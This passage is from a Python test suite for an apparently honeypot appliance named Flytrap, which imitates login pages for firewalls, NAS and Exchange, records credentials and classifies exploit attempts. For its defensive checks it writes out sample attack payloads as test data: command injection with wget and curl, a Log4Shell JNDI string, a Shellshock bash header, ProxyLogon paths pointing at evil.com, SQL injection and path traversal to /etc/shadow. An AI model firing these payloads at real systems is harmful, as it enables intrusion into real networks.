            {"name": "nic2", "persona": "hp-laserjet", "address": "192.0.2.193/24", "gateway": "198.51.100.1"},
            {"name": "nic3", "persona": "synology-nas", "address": "192.0.2.194/24", "gateway": "192.0.2.254"}]}
        problems = appliance.validate(doc, {"nic1": "a", "nic2": "b", "nic3": "c"}, True)
        self.assertTrue(any("nic1" in p and "no prefix length" in p for p in problems))
        self.assertTrue(any("nic1" in p and "outside" in p for p in problems))
        self.assertTrue(any("nic2" in p and "outside" in p for p in problems))
        self.assertFalse(any(p.startswith("nic3") for p in problems))


class OrganisationTests(unittest.TestCase):
    def test_domains_derive_from_organisation(self):
        from flytrap.config import dns_from, netbios_from
        self.assertEqual(netbios_from("Acme Widgets Ltd"), "ACMEWIDGETS")
        self.assertEqual(dns_from("Acme Widgets Ltd"), "acmewidgets.local")
        self.assertEqual(netbios_from("The Very Long Organisation Name plc"), "VERYLONGORGANIS")

    def test_load_with_org_and_overrides(self):
        tmp = tempfile.mkdtemp()
        try:
            path = os.path.join(tmp, "c.toml")
            with open(path, "w") as fh:
                fh.write('[appliance]\norganisation = "Acme Widgets Ltd"\n[alerts]\nprovider = "resend"\n'
                         '[[interface]]\nname = "nic1"\npersona = "windows-server"\n'
                         '[[interface]]\nname = "nic2"\npersona = "linux-server"\n'
                         'domain = "WORKGROUP"\ndns_domain = "dmz.local"\n')
            cfg = config.load(path, runtime_path="")
            self.assertEqual((cfg.domain, cfg.dns_domain), ("ACMEWIDGETS", "acmewidgets.local"))
            self.assertEqual(cfg.alerts.sender_name, "Flytrap (Acme Widgets Ltd)")
            from flytrap.services.smb import names_for

            def ctx(iface):
                return type("C", (), {"cfg": cfg, "iface": iface, "fill": {"hostname": "FS02"}})()
            self.assertEqual(names_for(ctx(cfg.interfaces[0]))["nb_domain"], "ACMEWIDGETS")
            n2 = names_for(ctx(cfg.interfaces[1]))
            self.assertEqual((n2["nb_domain"], n2["dns_computer"]), ("WORKGROUP", "fs02.dmz.local"))
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class NewPersonaTests(unittest.TestCase):
    def ctx(self, persona):
        from flytrap.personas import PERSONAS
        iface = type("I", (), {"name": "nic1", "label": "", "device": "", "ip": "192.0.2.5",
                               "domain": "", "dns_domain": ""})()
        return type("C", (), {"persona": PERSONAS[persona], "persona_name": persona, "iface": iface,
                              "fill": {"hostname": "EDGE01", "serial": "ABC1234", "fqdn": "edge01.corp.local",
                                       "ip": "192.0.2.5"}})()

    def req(self, method, path, body=b"", headers=None):
        from flytrap.services.http import Request
        path, _, query = path.partition("?")
        return Request(method, path, query, "HTTP/1.1", headers or {}, body)

    def test_every_persona_has_valid_services(self):
        from flytrap.personas import PERSONAS
        from flytrap.services.http import SITES
        from flytrap.__main__ import TCP_HANDLERS, UDP_TYPES
        import make_ova
        self.assertEqual(sorted(PERSONAS), sorted(appliance.PERSONAS))
        self.assertEqual(sorted(PERSONAS), sorted(make_ova.PERSONAS))
        self.assertEqual(len(PERSONAS), 21)
        for name, p in PERSONAS.items():
            self.assertIn(name, appliance.PERSONAS, name)
            for svc in p["services"]:
                if svc["type"] in ("http", "https"):
                    self.assertIn(svc["site"], SITES, f"{name}: site {svc['site']}")
                elif svc["type"] == "udplog" or (svc["type"] == "sip" and svc.get("proto") == "udp"):
                    self.assertIn(svc["type"], UDP_TYPES)
                elif svc["type"] not in ("snmp", "ssh"):
                    self.assertIn(svc["type"], TCP_HANDLERS, f"{name}: {svc['type']}")
            if p.get("snmp"):
                snmp.build_mib(p, {"hostname": "X", "serial": "S"}, 0)

    def test_login_pages_render(self):
        from flytrap.services import http as h
        cases = [("zyxel-usg", "zyxel-usg", "/", "USG FLEX 100"),
                 ("unifi-controller", "unifi", "/manage", "UniFi Network"),
                 ("dell-idrac", "idrac", "/restgui/start.html", "iDRAC9"),
                 ("hpe-ilo", "ilo", "/", "iLO 5"),
                 ("juniper-srx", "jweb", "/", "J-Web"),
                 ("synology-nas", "synology-dsm", "/", "SYNO.SDS.Session")]
        for persona, site, path, text in cases:
            status, _, body = h.SITES[site](self.req("GET", path), self.ctx(persona), False)
            self.assertEqual(status, 200, persona)
            self.assertIn(text, body, persona)
        status, headers, _ = h.SITES["cisco-ios"](self.req("GET", "/"), self.ctx("cisco-switch"), False)
        self.assertEqual(status, 401)
        self.assertIn("Basic", headers["WWW-Authenticate"])

    def test_json_and_header_logins_captured(self):
        from flytrap.services.http import _extract_creds
        unifi = self.req("POST", "/api/login", b'{"username":"admin","password":"ubnt","remember":true}',
                         {"content-type": "application/json"})
        self.assertIn(("admin", "ubnt", "JSON login /api/login"), _extract_creds(unifi))
        ilo = self.req("POST", "/json/login_session",
                       b'{"method":"login","user_login":"Administrator","password":"hunter2"}', {})
        self.assertEqual(_extract_creds(ilo)[0][:2], ("Administrator", "hunter2"))
        idrac = self.req("POST", "/sysmgmt/2015/bmc/session", b"", {"user": "root", "password": "calvin"})
        self.assertEqual(_extract_creds(idrac)[0][:2], ("root", "calvin"))

    def test_synology_dsm_logins(self):
        from flytrap.services import http as h
        from flytrap.personas import serial_for
        ctx = self.ctx("synology-nas")
        # the DSM web UI POSTs a form; scripts often GET auth.cgi with the credentials in the URL
        form = self.req("POST", "/webapi/entry.cgi", b"api=SYNO.API.Auth&version=7&method=login"
                        b"&account=admin&passwd=Synology1", {"content-type": "application/x-www-form-urlencoded"})
        self.assertEqual(h._extract_creds(form)[0][:2], ("admin", "Synology1"))
        url = self.req("GET", "/webapi/auth.cgi?api=SYNO.API.Auth&version=3&method=login&account=root&passwd=x")
        self.assertEqual(h._extract_creds(url)[0], ("root", "x", "URL query /webapi/auth.cgi"))
        status, _, body = h.SITES["synology-dsm"](url, ctx, True)
        self.assertEqual((status, body), (200, h.SYNO_FAIL))
        status, _, body = h.SITES["synology-dsm"](self.req("GET", "/webapi/query.cgi?api=SYNO.API.Info"), ctx, False)
        self.assertIn("SYNO.API.Auth", body)
        self.assertEqual(h._extract_creds(self.req("GET", "/?lang=enu")), [])   # plain query: nothing captured
        self.assertRegex(serial_for("NAS01", "synology-nas"), r"^2\d\d0PDN\d{6}$")

    def test_exploit_signatures(self):
        from flytrap.services.http import exploit_signature
        zy = self.req("POST", "/ztp/cgi-bin/handler", b'{"command":"setWanPortSt","mtu":"; wget http://x/a"}')
        self.assertEqual(exploit_signature(zy)[0], "attempt")
        self.assertIn("CVE-2022-30525", exploit_signature(zy)[1])
        l4s = self.req("POST", "/api/login", b'{"username":"a","password":"b","remember":"${jndi:ldap://x/a}"}')
        self.assertEqual(exploit_signature(l4s)[0], "attempt")
        jw = self.req("GET", "/?PHPRC=/dev/fd/0")
        self.assertEqual(exploit_signature(jw), ("attempt", "Juniper J-Web PHPRC injection (CVE-2023-36845)"))
        fgt = self.req("GET", "/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession")
        self.assertEqual(exploit_signature(fgt)[0], "attempt")
        # what nmap -sC and mass scanners do: probes, not attacks
        self.assertEqual(exploit_signature(self.req("GET", "/HNAP1"))[0], "probe")
        self.assertEqual(exploit_signature(self.req("GET", "/ztp/cgi-bin/handler"))[0], "probe")
        self.assertEqual(exploit_signature(self.req("GET", "/.git/config"))[0], "probe")
        self.assertIsNone(exploit_signature(self.req("GET", "/hp/device/SignIn/Index")))

    def test_probe_is_not_an_attempt_in_alert(self):
        from flytrap.alerting import Incident, render
        tmp = tempfile.mkdtemp()
        try:
            cfg = load_cfg(tmp)
            inc = Incident(src="192.0.2.98", first=1.0, last=2.0)
            inc.add(Event("exploit", "192.0.2.98", dst_ip="192.0.2.246", dst_port=80, persona="hp-laserjet",
                          detail={"severity": "probe", "signature": "D-Link HNAP probe", "method": "GET",
                                  "path": "/HNAP1"}), cfg.alerts)
            subject, text, _, _ = render(inc, cfg, lambda *a: False, "", False, 0)
            self.assertNotIn("EXPLOIT ATTEMPT", subject)
            self.assertIn("vulnerability probe", subject)
            self.assertIn("Vulnerability probes", text)
        finally:
            shutil.rmtree(tmp, ignore_errors=True)

    def test_exploit_reaches_alert(self):
        from flytrap.alerting import Incident, render
        tmp = tempfile.mkdtemp()
        try:
            cfg = load_cfg(tmp)
            inc = Incident(src="192.0.2.99", first=1.0, last=2.0)
            inc.add(Event("exploit", "192.0.2.99", dst_ip="192.0.2.246", dst_port=443, persona="zyxel-usg",
                          detail={"signature": "Zyxel ZTP command injection (CVE-2022-30525)",
                                  "method": "POST", "path": "/ztp/cgi-bin/handler", "body": "<x>"}), cfg.alerts)
            subject, text, html_body, _ = render(inc, cfg, lambda *a: False, "", False, 0)
            self.assertIn("EXPLOIT ATTEMPT", subject)
            self.assertIn("CVE-2022-30525", text)
            self.assertNotIn("<x>", html_body)
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class Release110PersonaTests(unittest.TestCase):
    """The nine 1.1.0 personas: login pages, credential capture and exploit classification."""
    ctx = NewPersonaTests.ctx
    req = NewPersonaTests.req
    # persona, site, login page path, text on it, form action, user field, password field
    LOGINS = [
        ("mitel-micollab", "micollab", "/portal/", "MiCollab", "/portal/j_security_check", "j_username", "j_password"),
        ("mitel-micollab", "micollab", "/awv/", "Audio, Web and Video", "/awv/login", "username", "password"),
        ("mitel-mbg", "mitel-mbg", "/server-manager/", "Server Manager", "/server-manager/login", "username", "password"),
        ("citrix-netscaler", "netscaler", "/logon/LogonPoint/index.html", "NetScaler Gateway", "/cgi/login",
         "login", "passwd"),
        ("cisco-cucm", "cucm", "/ccmadmin/showHome.do", "Cisco Unified CM Administration",
         "/ccmadmin/j_security_check", "j_username", "j_password"),
        ("cisco-cucm", "cucm", "/ucmuser/", "Self Care Portal", "/ucmuser/j_security_check", "j_username", "j_password"),
        ("veeam-backup", "veeam-em", "/login.aspx", "Veeam Backup Enterprise Manager", "/login.aspx", "username",
         "password"),
        ("fortigate", "fortigate", "/login", "FortiGate 60F", "/logincheck", "username", "secretkey"),
        ("fortigate", "fortigate", "/remote/login", "SSL-VPN", "/remote/logincheck", "username", "credential"),
        ("paloalto-globalprotect", "globalprotect", "/global-protect/login.esp", "GlobalProtect Portal",
         "/global-protect/login.esp", "user", "passwd"),
        ("paloalto-globalprotect", "globalprotect", "/php/login.php", "PA-440", "/php/login.php", "user", "passwd"),
        ("sonicwall", "sonicwall", "/sonicui/7/login/", "SonicWall", "/api/sonicos/auth", "user", "password"),
        ("sonicwall", "sonicwall", "/sslvpnLogin.html", "Virtual Office", "/cgi-bin/userLogin", "username", "password"),
        ("exchange-owa", "exchange", "/owa/auth/logon.aspx", "Outlook", "/owa/auth.owa", "username", "password"),
    ]

    # persona -> (attempt request, probe request); each is (method, path, body, headers)
    SIGS = {
        "mitel-micollab": (("GET", "/npm-pwg/..;/ReconcileWizard/reconcilewizard/sc/IDACall", b"", {}),
                           ("GET", "/ReconcileWizard/", b"", {})),
        "citrix-netscaler": (("GET", "/oauth/idp/.well-known/openid-configuration", b"", {"host": "a" * 24000}),
                             ("GET", "/oauth/idp/.well-known/openid-configuration", b"", {})),
        "cisco-cucm": (("POST", "/ccmadmin/userEdit.do", b"key=1' union select password from enduser--", {}),
                       ("GET", "/cucm-uds/users?name=a", b"", {})),
        "fortigate": (("GET", "/api/v2/cmdb/system/admin/admin", b"", {"forwarded": "for=127.0.0.1:8000;by=127.0.0.1:9000;", "user-agent": "Report Runner"}),
                      ("GET", "/api/v2/cmdb/system/admin", b"", {})),
        "paloalto-globalprotect": (("POST", "/ssl-vpn/hipreport.esp", b"x=1",
                                    {"cookie": "SESSID=/../../../opt/panlogs/tmp/device_telemetry/minute/x`curl${IFS}x`"}),
                                   ("GET", "/ssl-vpn/hipreport.esp", b"", {})),
        "sonicwall": (("GET", "/cgi-bin/jarrewrite.sh", b"", {"user-agent": "() { :; }; echo; /bin/bash -c id"}),
                      ("GET", "/cgi-bin/jarrewrite.sh", b"", {})),
        "exchange-owa": (("GET", "/autodiscover/autodiscover.json?@evil.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@evil.com", b"", {}),
                         ("GET", "/autodiscover/autodiscover.json", b"", {})),
    }

    def test_login_pages_render_and_capture(self):
        from flytrap.services import http as h
        for persona, site, path, text, action, ufield, pfield in self.LOGINS:
            status, _, body = h.SITES[site](self.req("GET", path), self.ctx(persona), False)
            self.assertEqual(status, 200, f"{persona} {path}")
            self.assertIn(text, body, f"{persona} {path}")
            self.assertIn(f'action="{action}"', body, f"{persona} {path}")
            self.assertIn(f'name="{ufield}"', body)
            self.assertIn(f'name="{pfield}"', body)
            form = self.req("POST", action, f"{ufield}=admin&{pfield}=Winter2026%21".encode(),
                            {"content-type": "application/x-www-form-urlencoded"})
            creds = h._extract_creds(form)
            self.assertEqual(creds[0][:2], ("admin", "Winter2026!"), f"{persona} {action}")
            self.assertIsNone(h.exploit_signature(self.req("GET", path)), f"{persona} {path} is browsing, not a probe")
            self.assertIsNone(h.exploit_signature(form), f"{persona} {action} login is not an exploit")
            h.SITES[site](form, self.ctx(persona), True)        # failed-login render must not raise

    def test_each_new_persona_has_attempt_and_probe(self):
        from flytrap.services.http import exploit_signature
        for persona, (attempt, probe) in self.SIGS.items():
            a = exploit_signature(self.req(attempt[0], attempt[1], attempt[2], attempt[3]))
            p = exploit_signature(self.req(probe[0], probe[1], probe[2], probe[3]))
            self.assertEqual(a[0] if a else None, "attempt", f"{persona}: {attempt[1]} -> {a}")
            self.assertEqual(p[0] if p else None, "probe", f"{persona}: {probe[1]} -> {p}")
        x = exploit_signature(self.req("GET", "/owa/", b"", {"cookie": "X-BEResource=localhost/owa/auth/x.js?~3"}))
        self.assertEqual(x, ("attempt", "Exchange ProxyLogon (CVE-2021-26855)"))
        self.assertEqual(exploit_signature(self.req("GET", "/php/ztp_gate.php/.js.map", b"",
                                                    {"x-pan-authcheck": "off"}))[0], "attempt")
        self.assertEqual(exploit_signature(self.req("POST", "/remote/hostcheck_validate", b"x" * 10,
                                                    {"transfer-encoding": "chunked"}))[0], "attempt")

    def test_non_http_signatures(self):
        """Veeam (TCP payload markers) and Mitel TP-240 (UDP): attempt on a payload, probe on contact."""
        from flytrap.personas import PERSONAS
        from flytrap.services.sip import UdpLog
        veeam = next(s for s in PERSONAS["veeam-backup"]["services"] if s["port"] == 9401)
        self.assertIn("CVE-2023-27532", veeam["signature"])
        self.assertTrue(any(m in b"...system.windows.data.objectdataprovider..." for m, _ in veeam["markers"]))
        events = []
        ctx = self.ctx("mitel-micollab")
        ctx.svc = next(s for s in PERSONAS["mitel-micollab"]["services"] if s["type"] == "udplog")
        ctx.hub = type("H", (), {"emit": lambda self, ev, device="": events.append(ev)})()
        proto = UdpLog(ctx)
        proto.datagram_received(b"\x00\x01junk", ("192.0.2.9", 4000))
        proto.datagram_received(b"call.startblast 2000 321", ("192.0.2.9", 4001))
        self.assertEqual([e.detail["severity"] for e in events], ["probe", "attempt"])
        self.assertIn("CVE-2022-26143", events[1].detail["signature"])
        self.assertFalse(hasattr(proto, "transport"))       # log-only: it has nothing to reply with

    def test_exchange_ntlm_over_http(self):
        import base64
        import struct
        from flytrap.services import http as h
        ctx = self.ctx("exchange-owa")
        neg = ntlm.NTLMSSP + struct.pack("<II", 1, 0xE2088297) + b"\x00" * 16
        req = self.req("POST", "/EWS/Exchange.asmx", b"", {"authorization": "NTLM " + base64.b64encode(neg).decode()})
        self.assertEqual(h._extract_creds(req), [])             # a NEGOTIATE names nobody
        status, headers, _ = h.SITES["exchange"](req, ctx, False)
        self.assertEqual(status, 401)
        ch = base64.b64decode(headers["WWW-Authenticate"].split(" ", 1)[1])
        self.assertTrue(ch.startswith(ntlm.NTLMSSP))
        dom, user, ws = "CORP".encode("utf-16-le"), "jbloggs".encode("utf-16-le"), "PC7".encode("utf-16-le")
        nt = os.urandom(48)
        off = 72
        payload = dom + user + ws + nt
        auth = (ntlm.NTLMSSP + struct.pack("<I", 3) + struct.pack("<HHI", 0, 0, off + len(payload)) +
                struct.pack("<HHI", len(nt), len(nt), off + len(dom) + len(user) + len(ws)) +
                struct.pack("<HHI", len(dom), len(dom), off) + struct.pack("<HHI", len(user), len(user), off + len(dom)) +
                struct.pack("<HHI", len(ws), len(ws), off + len(dom) + len(user)) +
                struct.pack("<HHI", 0, 0, off + len(payload)) + struct.pack("<I", 0xE2088215) + b"\x00" * 8) + payload
        req3 = self.req("POST", "/EWS/Exchange.asmx", b"",
                        {"authorization": "NTLM " + base64.b64encode(auth).decode()})
        creds = h._extract_creds(req3)
        self.assertEqual(creds[0][0], "CORP\\jbloggs")
        self.assertIsNone(creds[0][1])
        self.assertIn("NTLMv2", creds[0][2])
        status, headers, _ = h.SITES["exchange"](self.req("GET", "/Microsoft-Server-ActiveSync"), ctx, False)
        self.assertIn("Basic realm", headers["WWW-Authenticate"])


class SipTests(unittest.TestCase):
    REQ = ("{m} sip:100@192.0.2.5 SIP/2.0\r\nVia: SIP/2.0/UDP 198.51.100.7:5060;branch=z9hG4bK-1;rport\r\n"
           "From: \"sipvicious\"<sip:100@192.0.2.5>;tag=6334\r\nTo: \"sipvicious\"<sip:100@192.0.2.5>\r\n"
           "Call-ID: 1186433593\r\nCSeq: 1 {m}\r\nContact: <sip:100@198.51.100.7:5060>\r\n"
           "Max-Forwards: 70\r\nUser-Agent: friendly-scanner\r\n{extra}Accept: application/sdp\r\n"
           "Content-Length: 0\r\n\r\n")

    def run_one(self, method, extra=""):
        from flytrap.services import sip
        events = []

        def emit(kind, username=None, password=None, **detail):
            events.append((kind, username, password, detail))
        data = self.REQ.format(m=method, extra=extra).encode()
        return sip.handle(data, emit, "192.0.2.5", "Asterisk PBX"), events, data

    def test_options_gets_200_and_scanner_flagged(self):
        reply, events, data = self.run_one("OPTIONS")
        self.assertTrue(reply.startswith(b"SIP/2.0 200 OK"))
        self.assertIn(b"Allow: INVITE", reply)
        self.assertIn(b"Call-ID: 1186433593", reply)
        self.assertLessEqual(len(reply), len(data))                 # never amplifies
        kinds = [e[0] for e in events]
        self.assertIn("exploit", kinds)
        self.assertIn("friendly-scanner", next(e[3]["signature"] for e in events if e[0] == "exploit"))

    def test_register_challenge_then_digest_is_a_login(self):
        reply, events, _ = self.run_one("REGISTER")
        self.assertTrue(reply.startswith(b"SIP/2.0 401 Unauthorized"))
        self.assertIn(b'WWW-Authenticate: Digest realm="192.0.2.5"', reply)
        reply, events, _ = self.run_one("REGISTER", 'Authorization: Digest username="100", realm="192.0.2.5", '
                                        'nonce="abc", uri="sip:192.0.2.5", response="0123456789abcdef"\r\n')
        login = next(e for e in events if e[0] == "login")
        self.assertEqual(login[1], "100")
        self.assertIsNone(login[2])                                  # the digest is never stored as a password
        self.assertIn("0123456789abcdef", login[3]["extra"])
        self.assertTrue(reply.startswith(b"SIP/2.0 403"))

    def test_other_methods_and_junk(self):
        reply, _, _ = self.run_one("MESSAGE")
        self.assertTrue(reply.startswith(b"SIP/2.0 405"))
        self.assertIsNone(self.run_one("ACK")[0])
        from flytrap.services import sip
        out = []
        self.assertIsNone(sip.handle(b"\x16\x03\x01junk", lambda k, **d: out.append(k), "r", "a"))
        self.assertEqual(out, ["data"])
        tiny = b"OPTIONS sip:a SIP/2.0\r\n\r\n"                    # reply would be bigger: stay silent
        self.assertIsNone(sip.handle(tiny, lambda k, **d: None, "r", "a"))

    def test_rate_limit(self):
        from flytrap.services import sip
        sip._reply_budget.clear()
        allowed = [sip._allowed("198.51.100.99") for _ in range(20)]
        self.assertEqual(sum(allowed), sip.REPLIES_PER_SEC)


class UpgradeTests(unittest.TestCase):
    """flytrap-upgrade against a scratch root: no root rights, no systemd."""

    def setUp(self):
        from flytrap import upgrade
        self.up = upgrade
        self.tmp = tempfile.mkdtemp()
        self.root = os.path.join(self.tmp, "root")
        # a pretend 1.0.3 install: one file that 1.1.0 no longer ships, and the old version string
        pkg = os.path.join(self.root, "opt", "flytrap", "flytrap")
        os.makedirs(pkg)
        with open(os.path.join(pkg, "__init__.py"), "w") as fh:
            fh.write('"""Flytrap."""\n__version__ = "1.0.3"\n')
        with open(os.path.join(pkg, "retired.py"), "w") as fh:
            fh.write("# gone in 1.1.0\n")
        os.makedirs(os.path.join(self.root, "etc", "flytrap"))
        with open(os.path.join(self.root, "etc", "flytrap", "flytrap.toml"), "w") as fh:
            fh.write("# operator config: must survive\n")
        upgrade.ROOT = self.root

    def tearDown(self):
        self.up.ROOT = "/"
        shutil.rmtree(self.tmp, ignore_errors=True)

    def bundle(self, version="1.1.0", tamper=None, extra_member=None):
        """Build a bundle from this repo's rootfs, as build/make_update.py does (minus git)."""
        import gzip
        import io
        import tarfile
        rootfs = os.path.join(HERE, "..", "rootfs")
        man = self.up.build_manifest(rootfs, version)
        path = os.path.join(self.tmp, f"flytrap-update-{version}.tar.gz")
        with tarfile.open(path, "w:gz") as tar:
            def add(name, data, mode=0o644):
                info = tarfile.TarInfo(name)
                info.size, info.mode = len(data), mode
                tar.addfile(info, io.BytesIO(data))
            add("flytrap-update/MANIFEST.json", json.dumps(man).encode())
            for rel in man["files"]:
                with open(os.path.join(rootfs, *rel.split("/")), "rb") as fh:
                    data = fh.read()
                if rel == "opt/flytrap/flytrap/__init__.py":
                    data = f'"""Flytrap."""\n__version__ = "{version}"\n'.encode()
                    man["files"][rel]["sha256"] = hashlib_sha(data)
                if tamper and rel == tamper:
                    data += b"# evil\n"
                add(f"flytrap-update/rootfs/{rel}", data)
            if extra_member:
                add(extra_member, b"x")
        # manifest was edited for the __init__ rewrite: rewrite the archive with the final manifest
        with tarfile.open(path, "r:gz") as src:
            members = [(m, src.extractfile(m).read()) for m in src.getmembers()]
        with tarfile.open(path, "w:gz") as tar:
            for m, data in members:
                if m.name.endswith("MANIFEST.json"):
                    data = json.dumps(man).encode()
                    m.size = len(data)
                tar.addfile(m, io.BytesIO(data))
        return path

    def sha(self, path):
        return self.up.sha256_file(path)

    def test_upgrade_installs_and_keeps_config(self):
        b = self.bundle()
        log = []
        self.assertEqual(self.up.upgrade(b, expect_sha=self.sha(b), log=log.append), 0, log)
        self.assertEqual(self.up.installed_version(), "1.1.0")
        for rel in ("usr/local/sbin/flytrap-upgrade", "opt/flytrap/release-signers",
                    "opt/flytrap/flytrap/services/sip.py", "etc/systemd/system/flytrap.service"):
            self.assertTrue(os.path.isfile(os.path.join(self.root, rel)), rel)
        self.assertFalse(os.path.exists(os.path.join(self.root, "opt/flytrap/flytrap/retired.py")))
        self.assertFalse(os.path.exists(os.path.join(self.root, "etc/nftables.conf")))   # apply's job, never shipped
        with open(os.path.join(self.root, "etc/flytrap/flytrap.toml")) as fh:
            self.assertIn("must survive", fh.read())
        rec = json.load(open(os.path.join(self.root, "var/lib/flytrap-upgrade/installed.json")))
        self.assertEqual((rec["version"], rec["previous"]), ("1.1.0", "1.0.3"))
        # same version again: refused without --force
        with self.assertRaises(self.up.UpgradeError):
            self.up.upgrade(b, expect_sha=self.sha(b), log=log.append)
        # roll back to 1.0.3: retired file back, new files gone
        self.assertEqual(self.up.rollback(log=log.append), 0)
        self.assertEqual(self.up.installed_version(), "1.0.3")
        self.assertTrue(os.path.exists(os.path.join(self.root, "opt/flytrap/flytrap/retired.py")))
        self.assertFalse(os.path.exists(os.path.join(self.root, "opt/flytrap/flytrap/services/sip.py")))

    def test_refuses_unverified_tampered_and_escaping_bundles(self):
        b = self.bundle()
        with self.assertRaises(self.up.UpgradeError) as cm:
            self.up.upgrade(b, log=lambda *_: None)                # 1.0.x: no key, no checksum
        self.assertIn("--sha256", str(cm.exception))
        with self.assertRaises(self.up.UpgradeError):
            self.up.upgrade(b, expect_sha="0" * 64, log=lambda *_: None)
        t = self.bundle(tamper="opt/flytrap/flytrap/events.py")
        with self.assertRaises(self.up.UpgradeError) as cm:
            self.up.upgrade(t, expect_sha=self.sha(t), log=lambda *_: None)
        self.assertIn("does not match the manifest", str(cm.exception))
        e = self.bundle(extra_member="flytrap-update/../../etc/shadow")
        with self.assertRaises(self.up.UpgradeError):
            self.up.upgrade(e, expect_sha=self.sha(e), log=lambda *_: None)
        self.assertEqual(self.up.installed_version(), "1.0.3")      # nothing changed
        self.assertFalse(self.up.path_ok("etc/shadow"))
        self.assertFalse(self.up.path_ok("opt/flytrap/../../etc/shadow"))
        self.assertFalse(self.up.path_ok("etc/nftables.conf"))
        self.assertTrue(self.up.path_ok("usr/local/sbin/flytrap-upgrade"))

    def test_signature_against_release_key(self):
        if not shutil.which("ssh-keygen"):
            self.skipTest("ssh-keygen not available")
        b = self.bundle()
        key = os.path.join(self.tmp, "k")
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", "t", "-f", key], check=True,
                       stdin=subprocess.DEVNULL)
        subprocess.run(["ssh-keygen", "-Y", "sign", "-f", key, "-n", "flytrap-update", b], check=True,
                       capture_output=True, stdin=subprocess.DEVNULL)
        signers = os.path.join(self.root, "opt", "flytrap", "release-signers")
        pub = open(key + ".pub").read().split()
        with open(signers, "w", newline="\n") as fh:
            fh.write(f'flytrap-release namespaces="flytrap-update" {pub[0]} {pub[1]}\n')
        self.assertIn("signature", self.up.verify(b, None, None))
        other = os.path.join(self.tmp, "other")
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", "o", "-f", other], check=True,
                       stdin=subprocess.DEVNULL)
        os.remove(b + ".sig")
        subprocess.run(["ssh-keygen", "-Y", "sign", "-f", other, "-n", "flytrap-update", b], check=True,
                       capture_output=True, stdin=subprocess.DEVNULL)
        with self.assertRaises(self.up.UpgradeError):
            self.up.verify(b, None, None)

    def test_shipped_signers_file_is_well_formed(self):
        with open(os.path.join(HERE, "..", "rootfs", "opt", "flytrap", "release-signers")) as fh:
            line = fh.read().strip()
        self.assertRegex(line, r'^flytrap-release namespaces="flytrap-update" ssh-ed25519 AAAA\S+$')

    def test_update_iso_bundle_choice(self):
        pick = self.up.pick_bundle
        self.assertEqual(pick(["README.txt", "flytrap-update-1.1.0.tar.gz", "flytrap-update-1.1.0.tar.gz.sig",
                               "flytrap-update-1.10.0.tar.gz", "flytrap-update-1.9.2.tar.gz"]),
                         "flytrap-update-1.10.0.tar.gz")
        self.assertIsNone(pick(["install.sh", "flytrap-update-1.1.0.tar.gz.sig", "flytrap-update-x.tar.gz",
                                "../flytrap-update-1.2.0.tar.gz"]))

    def test_iso_mode_refuses_off_appliance(self):
        with self.assertRaises(self.up.UpgradeError):
            self.up.from_media()

    def test_iso_boot_unit_ships_and_is_enabled(self):
        unit = "flytrap-upgrade-iso.service"
        self.assertIn(unit, self.up.ENABLE)
        with open(os.path.join(HERE, "..", "rootfs", "etc", "systemd", "system", unit)) as fh:
            text = fh.read()
        self.assertIn("ExecStart=/usr/local/sbin/flytrap-upgrade --iso --boot", text)
        with open(os.path.join(HERE, "..", "provision", "provision.sh")) as fh:
            self.assertIn(unit, fh.read())
        man = self.up.build_manifest(os.path.join(HERE, "..", "rootfs"), "1.1.0")
        self.assertIn("etc/systemd/system/" + unit, man["files"])


def hashlib_sha(data: bytes) -> str:
    import hashlib
    return hashlib.sha256(data).hexdigest()


class EgressAndFlushTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.cfg = load_cfg(self.tmp)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_egress_alert_has_its_own_wording(self):
        from flytrap.alerting import Incident, render
        t0 = time.time()
        inc = Incident(src="appliance-egress", first=t0 - 10, last=t0)
        inc.add(Event("outbound_blocked", "appliance-egress", dst_port=443, service="firewall",
                      detail={"line": "blocked TCP 192.0.2.246 -> 198.51.100.7:443 uid=996"}, ts=t0),
                self.cfg.alerts)
        subject, text, html_body, _ = render(inc, self.cfg, lambda *a: False, "", False, 0)
        self.assertIn("OUTBOUND BLOCKED on", subject)
        self.assertNotIn("Treat the source as suspect", text)
        self.assertNotIn("Port scan", text)
        self.assertIn("198.51.100.7:443", text)
        self.assertIn("What to do", text)
        self.assertNotIn("1970", text)

    def test_shutdown_flush_keeps_real_times(self):
        mailer = FakeMailer()
        agg = Aggregator(self.cfg, mailer)
        t0 = time.time()
        agg.add(Event("connect", "192.0.2.77", dst_ip="192.0.2.246", dst_port=80, ts=t0))
        asyncio.run(agg.tick(now=t0 + 10 ** 6))        # what __main__ does on shutdown
        self.assertEqual(len(mailer.sent), 1)
        text = mailer.sent[0][1]
        self.assertNotIn("1970", text)
        self.assertIn(time.strftime("%Y-%m-%d", time.gmtime(t0)), text)


class WebUiTests(unittest.TestCase):
    """The per-persona lookalike pages: every listed static file exists, pages render, creds still captured."""

    def setUp(self):
        from flytrap import webui
        from flytrap.services import http
        self.webui, self.http = webui, http

    def test_every_static_route_resolves(self):
        base = os.path.dirname(self.webui.__file__)
        sites = [d for d in os.listdir(base) if os.path.isfile(os.path.join(base, d, "static.txt"))]
        self.assertGreaterEqual(len(sites), 15)
        for site in sites:
            for path in self.webui._routes(site):
                got = self.webui.serve(site, path)
                self.assertIsNotNone(got, f"{site} {path}")
                headers, data = got
                self.assertTrue(data, f"{site} {path} is empty")
                if path.endswith(".ico"):
                    self.assertEqual(data[:4], bytes([0, 0, 1, 0]), f"{site} {path} is not an icon")

    def test_static_lookup_refuses_traversal(self):
        self.assertIsNone(self.webui.static("exchange", "../__init__.py"))
        self.assertIsNone(self.webui.static("../flytrap", "__init__.py"))

    def test_render_escapes_values(self):
        out = self.webui.render("exchange", "logon.html", build="15.2.1544", destination='"><script>x</script>',
                                username="", error_style="")
        self.assertNotIn("<script>x</script>", out)
        self.assertNotIn("{{", out)

    def test_no_em_dashes_in_pages(self):
        base = os.path.dirname(self.webui.__file__)
        for root, _, files in os.walk(base):
            for f in files:
                with open(os.path.join(root, f), "rb") as fh:
                    self.assertNotIn("\u2014".encode(), fh.read(), os.path.join(root, f))

